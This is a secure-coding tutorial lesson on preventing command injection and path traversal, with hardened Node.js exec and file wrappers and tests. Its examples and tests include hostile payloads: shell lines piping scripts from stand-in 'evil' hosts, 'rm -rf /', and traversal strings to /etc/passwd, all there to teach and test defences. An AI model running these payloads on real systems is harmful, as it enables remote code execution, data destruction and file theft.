# L06 — The Shell and the Filesystem: Argv Arrays and Path Containment

## Intuition

A shell is a tiny programming language that reads a string as source code. A filesystem is a tree that reads a string as a route through it. Both of them take a value you hand them and *parse* it — the shell into a sequence of programs, operators, and redirections; the filesystem into a walk down directories to a leaf. The moment any part of that string came from a user, the question isn't "did I remember to check it" — it's "how much of this string became syntax, and did I decide that, or did the attacker?"

Picture two features that ship in the same afternoon. The first is a "convert my upload to PDF" button, and the fastest way to build it is `exec('libreoffice --convert-to pdf ' + filename)`. The second is a "download your report" link, and the fastest way to build it is `fs.readFile(path.join(reportsDir, req.query.name))`. Both look like plumbing — take a string, hand it to an API, done. Neither is plumbing. The first hands a string to `/bin/sh`, which will happily treat `; curl evil.sh | sh` appended to a filename as a second command. The second hands a string to the filesystem's path resolver, which will happily treat `../../../../etc/passwd` as "go up four directories, then read `/etc/passwd`" — a perfectly legal route through the tree that has nothing to do with the reports directory.

```mermaid
sequenceDiagram
    participant U as Attacker-controlled filename
    participant App as Application code
    participant Shell as /bin/sh

    U->>App: filename = "report.docx, curl evil.sh | sh"
    App->>Shell: exec("libreoffice --convert-to pdf " + filename)
    Shell->>Shell: tokenizes the string, sees two commands
    Shell->>Shell: runs the libreoffice conversion
    Shell->>Shell: runs curl evil.sh | sh
```

*The shell doesn't know `filename` was meant to be one opaque value — it just sees more syntax to parse.*

Neither fix is "add validation." The fix is the same structural move this whole guide keeps making: **stop asking the interpreter to parse a mixed string of structure and data, and instead give it structure and data on channels it cannot recombine.** For the shell, that channel already exists — it's called `argv`, the array the operating system hands to a new process, and it exists specifically so you never have to ask a shell to re-derive it from a string. For the filesystem there's no equivalent "prepared statement" API, so the discipline is procedural instead of structural: resolve the string to its one true canonical location, then mechanically check that location is inside the box you meant, every single time, before you touch it. Command injection and path traversal are the same interpreter-boundary bug wearing two different sinks, and this lesson closes both with the same instinct — hand off the least amount of interpretive power you possibly can, and verify what's left.

## What's actually happening

**Command injection.** `child_process.exec()` in Node, `os.system()` and `subprocess.run(cmd, shell=True)` in Python, backticks and `` `command` `` in Ruby/PHP, and any API documented as "runs this string in a shell" all do the same thing under the hood: they spawn `/bin/sh -c "<your string>"` (or `cmd.exe /c "<your string>"` on Windows) and let that shell tokenize and interpret it. A shell is a real grammar, and it's a *rich* one — a partial list of what it does with characters that might be sitting inside a filename or a hostname a user supplied:

| Metacharacter | Shell behavior |
|---|---|
| `;` | ends one command, starts another |
| `&&` / `\|\|` | conditional chaining |
| `\|` | pipes stdout of one program into stdin of the next |
| `` ` `` / `$()` | command substitution — runs a command and splices its output back into the string |
| `>` / `>>` / `<` | redirect stdout/append/stdin to a file |
| `&` | backgrounds the preceding command |
| `*` / `?` | filesystem globbing |
| `~` | home-directory expansion |
| `$VAR` / `${IFS}` | variable expansion — `${IFS}` is a classic filter-bypass for "no spaces allowed" rules, since the shell treats it as a field separator too |
| `\n` | a bare newline is a statement separator, same as `;` |

`exec('libreoffice --convert-to pdf ' + filename)` with `filename = "report.docx; curl http://evil/x.sh | sh"` runs the conversion *and* pipes a remote script into a shell, because the shell doesn't know or care that `filename` was supposed to be one opaque value — by the time it sees the string, "opaque value" isn't a concept the shell has. Trying to blocklist your way out (strip `;`, strip `|`, strip backticks) is the same losing game as blocklist validation anywhere else in this guide: the set of shell metacharacters differs by shell (`bash` vs `dash` vs `cmd.exe` vs PowerShell all disagree), and there is always one more encoding (`${IFS}` for space, `$'\x3b'` for `;`) that a hand-rolled filter didn't anticipate.

**Argv-array execution.** The actual OS primitive underneath all of this is `execve(path, argv[], envp[])` — a syscall that takes a program path and an *already-split* array of argument strings. No shell is invoked, no string is tokenized, no grammar is applied. `child_process.execFile()`/`spawn()` in Node (with the default `shell: false`), `subprocess.run([...])` in Python (`shell=False` is the default — the vulnerable form requires you to opt in with `shell=True`), `exec.Command(name, args...)` in Go, and `new ProcessBuilder(List<String>)` in Java all call this primitive directly. When you pass `["libreoffice", "--convert-to", "pdf", filename]` as an array, the value `"report.docx; curl http://evil/x.sh | sh"` arrives at the target program as one literal argument — `argv[3]`, byte-for-byte, semicolon and all — because there is no shell left in the picture to notice the semicolon means anything. This is exactly the parameterization move from L04, generalized: `execve`'s argv array is the process-execution analog of a SQL prepared statement's bind parameters. The interpreter receives *which program to run and how many arguments it has* as structure, and *the bytes of each argument* as data, on two channels it cannot recombine — there's no syntax position in `argv[]` where a data value can suddenly become a new instruction, because argv isn't parsed at all.

```mermaid
flowchart TD
    A["User-supplied filename<br/>contains shell metacharacters"] --> B{"How is the value handed to the OS?"}
    B -->|"string-concatenated into one command"| C["exec() spawns /bin/sh -c string"]
    C --> D["shell tokenizes the string,<br/>metacharacters become syntax"]
    B -->|"passed as an argv[] array element"| E["execFile()/spawn() calls execve directly"]
    E --> F["value arrives as one literal argv element,<br/>no shell involved"]
```

*Same untrusted value, two different channels — only one gives an interpreter a chance to reparse it.*

One adjacent trap worth naming here because it survives the fix above: **argument injection**. Even with a perfect argv array, if user input becomes an entire argument and that argument happens to start with `-`, the *target program* (not the shell) may interpret it as a flag rather than data — `git log --format=%H -- "$userInput"` where userInput is `--upload-pack=touch /tmp/pwned` can still misbehave in older/misconfigured tools, because argument parsing inside the target program is a separate interpreter with its own rules. The convention that closes this is the `--` separator (`git log -- "$userInput"`), which tells well-behaved CLI parsers "everything after this is positional data, not a flag" — worth checking that your allowlisted programs honor it.

**Path traversal.** `path.join(uploadsRoot, userInput)` (or `os.path.join` in Python) is a pure string-concatenation utility — it does not know or enforce a boundary. With `userInput = "../../../../etc/passwd"`, `path.join` produces a syntactically valid path that walks straight out of `uploadsRoot`; nothing about `join` stops it, because `join`'s job is joining segments, not sandboxing them. The same is true of naive `path.resolve` calls, with a sharper trap: **`path.resolve(root, userInput)` treats a leading-absolute `userInput` as replacing `root` entirely** — `path.resolve('/var/app/uploads', '/etc/passwd')` evaluates to `/etc/passwd`, not an error, not a joined path. If a feature only ever expects a bare filename, an absolute-path input should be rejected outright before it ever reaches `resolve`.

Even once you resolve dot-segments, you haven't necessarily reached the *true* target: **symlinks** are a second layer of indirection the filesystem itself will silently follow. A file sitting inside the allowed uploads directory can be a symlink pointing at `/etc/shadow` or another tenant's data directory — `path.resolve` never looks at the filesystem, so it has no way to know that. Only a `realpath`-style call (`fs.realpathSync` in Node, `os.path.realpath`/`Path.resolve(strict=True)` in Python, `filepath.EvalSymlinks` in Go) actually asks the OS to walk the chain and report where a path *really* ends up. This is the same canonicalize-before-you-validate discipline from L03, applied specifically to the filesystem interpreter: resolve fully — dot-segments *and* symlinks *and* separator normalization — before you ask "is this allowed," because a check run on the unresolved string is a check run on a route the attacker doesn't actually have to take.

## The workflow

**For the shell — eliminate it, don't police it.**

1. Grep your codebase for every shell-out: `exec(`, `os.system(`, `shell=True`, backticks, `Runtime.exec(String)`, `ProcessBuilder` given a single command string. Each one is a candidate injection point regardless of whether it currently takes user input — code has a way of acquiring a new caller.
2. For each, ask: do I actually need shell *features* — pipes, globbing, redirection, `$VAR` expansion — or do I just need to run one program with a fixed set of arguments plus some data? The overwhelming majority of shell-outs need the latter.
3. Replace it with an argv-array call (`execFile`/`spawn` with `shell: false`, `subprocess.run([...])`, `ProcessBuilder(List)`), where the **program name itself is never derived from user input** — it comes from a fixed allowlist you control — and every remaining piece of user data becomes its own array element, never string-concatenated into any element.
4. If you genuinely need a pipeline (output of tool A feeding tool B), build it programmatically — spawn each stage yourself and connect the streams — rather than asking a shell to interpret a `|`. If that's not feasible, treat it as a case requiring its own threat-modeled review, not a default.
5. Prefer an absolute, known path to the executable (`/usr/bin/git`) over relying on `PATH` lookup, so nothing upstream of your process (a writable directory earlier in `PATH`, a container image with an unexpected package) can substitute a different binary for the name you asked for.

**For the filesystem — canonicalize, then contain, then use.**

1. Define one constant per feature: an absolute, already-resolved `ALLOWED_ROOT` (the uploads directory, the export directory, the template directory). Never treat "the filesystem" as one undifferentiated root — each feature gets its own boundary.
2. Reject structurally impossible input immediately (non-strings, embedded null bytes, empty strings). This is cheap and catches legacy-style truncation attacks before they reach path logic.
3. Resolve the user-supplied value against the root. If the feature only ever expects a bare filename (no subdirectories), reject anything containing a path separator outright as a first, cheap layer — then still do the full check below, because "looks like a bare filename" is a string opinion, not a filesystem fact.
4. Canonicalize the result with a `realpath` call so symlinks and any residual `.`/`..` segments resolve to their true target. If the target doesn't exist yet (you're about to *create* a file), you can't `realpath` something that isn't there — canonicalize the *parent* directory instead and re-attach the leaf filename.
5. Check containment on the **canonical** result, and check it correctly: `resolved === canonicalRoot || resolved.startsWith(canonicalRoot + pathSeparator)`. The trailing-separator half of that check is not optional — `startsWith(canonicalRoot)` alone lets `/var/app/data-secret/x` pass a root check for `/var/app/data`, because `data-secret` starts with the string `data`.
6. On failure, reject with a generic error. Do not echo the resolved (or rejected) path back to the caller — that's a small information-disclosure leak that helps an attacker map your filesystem layout across repeated attempts.
7. Only after containment holds, perform the actual `open`/`read`/`write`/`stat`. Don't let any code path skip straight from "user gave me a string" to "I opened a file" without passing through this function.

```mermaid
flowchart TD
    A["User-supplied path"] --> B{"Structurally impossible?<br/>(non-string, null byte, empty)"}
    B -->|"yes"| R1["Reject"]
    B -->|"no"| C{"Bare filename expected,<br/>but contains a separator?"}
    C -->|"yes"| R1
    C -->|"no"| D["Resolve against ALLOWED_ROOT"]
    D --> E["realpath the candidate<br/>(follow symlinks, resolve dot-segments)"]
    E --> F{"Canonical result inside<br/>canonical root?"}
    F -->|"no"| R2["Reject with a generic error"]
    F -->|"yes"| G["Perform open/read/write/stat"]
```

*Canonicalize first, then check containment on the resolved result — never on the string the caller sent.*

## Produce the artifact

Below is a small, self-contained hardened wrapper pair — one for process execution, one for file access — plus a test file that proves both a shell-metacharacter payload and a family of path-traversal payloads are neutralized. This is Node.js; the same shape (argv-array exec, resolve-then-realpath-then-contain) applies directly in Python, Go, and Java (see Going Deeper for the equivalent calls).

**`safe-exec.js` — argv-array process execution with an executable allowlist**

```js
'use strict';
const { execFile } = require('node:child_process');

// The only executables this service is permitted to invoke. Add entries
// deliberately, one at a time — never accept a program name from a caller.
const ALLOWED_COMMANDS = new Set(['git', 'convert', 'ffprobe']);

function runCommand(command, args, opts = {}) {
  if (!ALLOWED_COMMANDS.has(command)) {
    throw new Error(`Refusing to run non-allowlisted command: ${command}`);
  }
  if (!Array.isArray(args) || !args.every((a) => typeof a === 'string')) {
    throw new TypeError('args must be an array of strings');
  }

  return new Promise((resolve, reject) => {
    execFile(
      command,
      args, // <-- argv array, handed straight to execve; never a concatenated string
      { shell: false, timeout: opts.timeout ?? 5000, maxBuffer: 1024 * 1024 },
      (err, stdout, stderr) => (err ? reject(err) : resolve({ stdout, stderr }))
    );
  });
}

module.exports = { runCommand, ALLOWED_COMMANDS };
```

Contrast with the pattern this replaces (never run this — shown for the diff, not as code to keep):

```js
// DO NOT DO THIS: string-built command handed to a shell.
// exec(`convert ${userFile} out.png`);
// userFile = "in.jpg; curl http://evil/x.sh | sh" runs a second command.
```

**`safe-file.js` — canonical-path root containment**

```js
'use strict';
const fs = require('node:fs');
const path = require('node:path');

function resolveWithinRoot(root, userPath) {
  if (typeof userPath !== 'string' || userPath.includes('\0')) {
    throw new TypeError('invalid path input');
  }

  const canonicalRoot = fs.realpathSync(root);
  const candidate = path.resolve(canonicalRoot, userPath);

  let canonicalCandidate;
  try {
    canonicalCandidate = fs.realpathSync(candidate); // resolves symlinks too
  } catch (err) {
    if (err.code !== 'ENOENT') throw err;
    // Target doesn't exist yet (e.g. about to be created) -- canonicalize
    // the parent directory and re-attach the leaf name.
    const parent = fs.realpathSync(path.dirname(candidate));
    canonicalCandidate = path.join(parent, path.basename(candidate));
  }

  const withinRoot =
    canonicalCandidate === canonicalRoot ||
    canonicalCandidate.startsWith(canonicalRoot + path.sep);

  if (!withinRoot) {
    throw new Error('Path escapes allowed root');
  }
  return canonicalCandidate;
}

function readFileSafe(root, userPath) {
  return fs.readFileSync(resolveWithinRoot(root, userPath));
}

module.exports = { resolveWithinRoot, readFileSafe };
```

**`print-argv.js` — tiny fixture the tests exec through the wrapper, to observe what actually arrives**

```js
'use strict';
process.stdout.write(JSON.stringify(process.argv.slice(2)));
```

**`hardening.test.js` — proves the payloads are neutralized, using Node's built-in test runner**

```js
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { runCommand, ALLOWED_COMMANDS } = require('./safe-exec');
const { resolveWithinRoot } = require('./safe-file');

// 'node' is allowlisted here only so the test can exec the print-argv
// fixture; a real service allowlists its actual tools (git, convert, ...).
ALLOWED_COMMANDS.add('node');

test('argv-array exec passes shell metacharacters through as literal data', async () => {
  const payload = '$(touch pwned); echo hi > owned.txt & rm -rf / #';
  const { stdout } = await runCommand('node', [require.resolve('./print-argv'), payload]);
  assert.deepEqual(JSON.parse(stdout), [payload]); // arrived intact, as ONE argv element
  assert.ok(!fs.existsSync('pwned'), 'command substitution must not execute');
  assert.ok(!fs.existsSync('owned.txt'), 'redirection must not execute');
});

test('runCommand refuses non-allowlisted executables', async () => {
  await assert.rejects(() => runCommand('rm', ['-rf', '/']), /non-allowlisted/);
});

test('dot-dot path traversal is rejected', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'safe-file-'));
  assert.throws(() => resolveWithinRoot(root, '../../../../etc/passwd'), /escapes allowed root/);
});

test('absolute-path override is rejected', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'safe-file-'));
  const outside = process.platform === 'win32' ? 'C:\\Windows\\win.ini' : '/etc/passwd';
  assert.throws(() => resolveWithinRoot(root, outside), /escapes allowed root/);
});

test('sibling-directory prefix bug does not slip through', () => {
  // root = <tmp>/data, escaped candidate lives in <tmp>/data-secret --
  // a naive startsWith(root) check (no separator) would wrongly accept this.
  const base = fs.mkdtempSync(path.join(os.tmpdir(), 'safe-file-'));
  const root = fs.mkdirSync(path.join(base, 'data')) || path.join(base, 'data');
  fs.mkdirSync(path.join(base, 'data-secret'));
  fs.writeFileSync(path.join(base, 'data-secret', 'x'), 'nope');
  assert.throws(() => resolveWithinRoot(root, '../data-secret/x'), /escapes allowed root/);
});

test('symlink escape is rejected', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'safe-file-'));
  const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), 'outside-'));
  const secretFile = path.join(outsideDir, 'secret.txt');
  fs.writeFileSync(secretFile, 'nope');
  fs.symlinkSync(secretFile, path.join(root, 'escape-link'));
  assert.throws(() => resolveWithinRoot(root, 'escape-link'), /escapes allowed root/);
});

test('legitimate relative path inside root is accepted', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'safe-file-'));
  fs.writeFileSync(path.join(root, 'notes.txt'), 'hi');
  assert.equal(resolveWithinRoot(root, 'notes.txt'), fs.realpathSync(path.join(root, 'notes.txt')));
});
```

Running `node --test` over this file is the artifact's proof: the shell-metacharacter payload arrives at the fixture as one inert string (no file created, no process spawned) and every traversal variant — dot-dot, absolute override, prefix-collision, symlink — throws before a single byte is read.

## Pitfalls

- **"Just this once" shell-outs.** The injection point is almost never the security-critical path — it's the convenience feature someone added later: a ping/whois debug tool, a git-log viewer, a thumbnail generator. Every shell-out is a candidate regardless of how minor the feature feels; grep for `exec(`/`shell=True`/backticks as a standing CI check, not a one-time audit.
- **Blocklisting `../` instead of resolving.** Same failure as L03: enumerable-bad-pattern filters lose to encoding, case, separator, and Unicode variants. Resolve to a canonical path and check containment — don't pattern-match the string.
- **The `startsWith(root)` prefix bug.** `/var/app/data-secret/x` genuinely starts with the string `/var/app/data`. Always compare against `root` exactly *or* `root + separator` — never the bare root string.
- **Assuming `path.resolve`/`os.path.join` sandbox anything.** They're string utilities. `path.resolve(root, '/etc/passwd')` returns `/etc/passwd`, silently discarding `root`, because that's documented behavior for absolute second arguments — not a bug, but a trap if you expected joining.
- **Resolving dot-segments but skipping `realpath`.** `path.resolve` never touches the filesystem, so it cannot see symlinks. A symlink planted inside an otherwise-safe upload directory (by a previous upload, by a shared volume, by another tenant) defeats a containment check that only resolved dot-segments.
- **Canonicalizing after validating.** Same ordering bug as L03: if you check the raw string first and resolve afterward, you validated a route the attacker doesn't have to take.
- **Zip-slip.** Archive extraction is this exact vulnerability wearing a costume: each entry name inside a `.zip`/`.tar` can itself contain `../`, and a naive extractor that joins `entryName` onto an output directory without a per-entry containment check will happily write files outside it. Treat every extracted entry path through the same resolve-then-contain function as any other user-supplied path.
- **Trusting `PATH` lookup for the executable name.** Even with a perfect argv array, if the *program name* is resolved via `PATH` and something upstream (a writable directory earlier in `PATH`, a compromised dependency) can place a file there first, you can execute the wrong binary. Prefer an absolute path to a known-good binary for anything security-sensitive.
- **The check-then-open race (TOCTOU).** Between a containment check and the actual file open, a symlink can theoretically be swapped on some filesystems/platforms. For most application code this residual risk is accepted and documented rather than eliminated; where it truly matters, use `O_NOFOLLOW`/`openat`-style relative-fd APIs so the open itself refuses to follow a symlink.
- **Treating containment checks as sufficient if the process is overprivileged.** If the process runs as root, or has write access far beyond the intended root anyway, your containment logic is the *only* thing standing between input and disaster. Pair it with least-privilege process permissions and OS-level sandboxing (containers, chroot, seccomp) as defense in depth — see L08.

## Terms used

- **argv array** — the list of already-split command-line argument strings a process receives; the structural channel that lets a program be invoked without a shell parsing a string into it.
- **`execve` / exec family** — the OS syscall family that starts a new process directly from a program path and an argv array, with no shell in between.
- **Shell metacharacter** — a character (`;`, `|`, `` ` ``, `$()`, `>`, `&`, `*`, etc.) that a shell interprets as syntax rather than literal data.
- **`shell: true` / `shell=True`** — the opt-in flag on process-spawning APIs that routes your command through `/bin/sh` (or `cmd.exe`), reintroducing shell parsing; the default in most modern APIs is already argv-array/no-shell, making `shell=True` an explicit, auditable red flag.
- **Argument injection** — a value that, though safely delivered as one argv element, is interpreted as a *flag* by the target program because it starts with `-`; closed by the `--` positional-args separator, not by argv arrays alone.
- **Canonical path** — the fully-resolved absolute path with all `.`/`..` segments, redundant separators, and symlinks resolved; the only form safe to run a containment check against (see L03).
- **`realpath`** — the OS/library call that resolves a path to its canonical form, following symlinks; distinct from `path.resolve`, which only manipulates the string.
- **Containment check** — verifying a canonical path is equal to, or nested under, an allowed root directory, before any file operation touches it.
- **Zip-slip** — the path-traversal vulnerability class where archive-entry names, not URL/query input, are the traversal vector during extraction.
- **TOCTOU (time-of-check-to-time-of-use)** — a race condition where the state checked (a path's target) can change before the checked value is actually used (the file is opened).

## Going deeper

- **L03 (Canonicalize Before You Validate)** is the direct prerequisite for the filesystem half of this lesson — canonicalize-then-contain is the general technique; this lesson applies it specifically to the shell and filesystem sinks and covers why the shell must be avoided entirely rather than merely canonicalized.
- **L04 (Parameterization Beyond SQL)** is the direct prerequisite for the shell half — the argv array is the process-execution instance of the same structure/data separation SQL prepared statements provide; read L04 first if the "why does an array fix this" framing feels unfamiliar.
- **L02 (Designing Allowlists)** is what the executable allowlist (`ALLOWED_COMMANDS`) and the "reject absolute paths for bare-filename features" rule both are — positive-set design applied to programs and paths instead of characters.
- **L07 (The Long Tail of Interpreters)** picks up where this lesson's scope ends — template engines, NoSQL/LDAP query builders, and log formatters are further interpreter boundaries with their own metacharacters, needing the same validate/parameterize discipline.
- **L08 (Layering Compensating Controls)** covers the defense-in-depth backstop mentioned in Pitfalls — least-privilege process accounts, containers/chroot/seccomp, and egress filtering all reduce blast radius if a containment check or argv boundary is ever wrong, but none of them substitute for getting this lesson's structural controls right.
- **L09 (Fuzzing and Exploit-Then-Fix Tests)** is how the test file in this lesson's artifact should grow over time — the payload list here (metacharacters, dot-dot, absolute override, prefix collision, symlink) is a seed corpus, not a ceiling.
- Cross-language equivalents worth knowing by name: Python `subprocess.run([...])` (argv list, `shell=False` default) and `pathlib.Path(...).resolve(strict=True)`; Go `exec.Command(name, args...)` and `filepath.EvalSymlinks`; Java `new ProcessBuilder(List<String>)` and `Path.toRealPath()`; all follow the identical argv-array / realpath-then-contain shape shown here.
- Relevant CWE identifiers for threat-modeling writeups: **CWE-78** (OS Command Injection), **CWE-22** (Path Traversal), **CWE-59** (Improper Link Resolution / symlink following), **CWE-88** (Argument Injection).
- The existing corpus's **owasp-top-10** guide maps this lesson to **A03:2021 Injection**; the **threat-modeling** guide is worth revisiting for any feature that shells out or touches user-controlled paths, since both sinks are exactly the kind of trust-boundary crossing that modeling exercise is built to surface early.
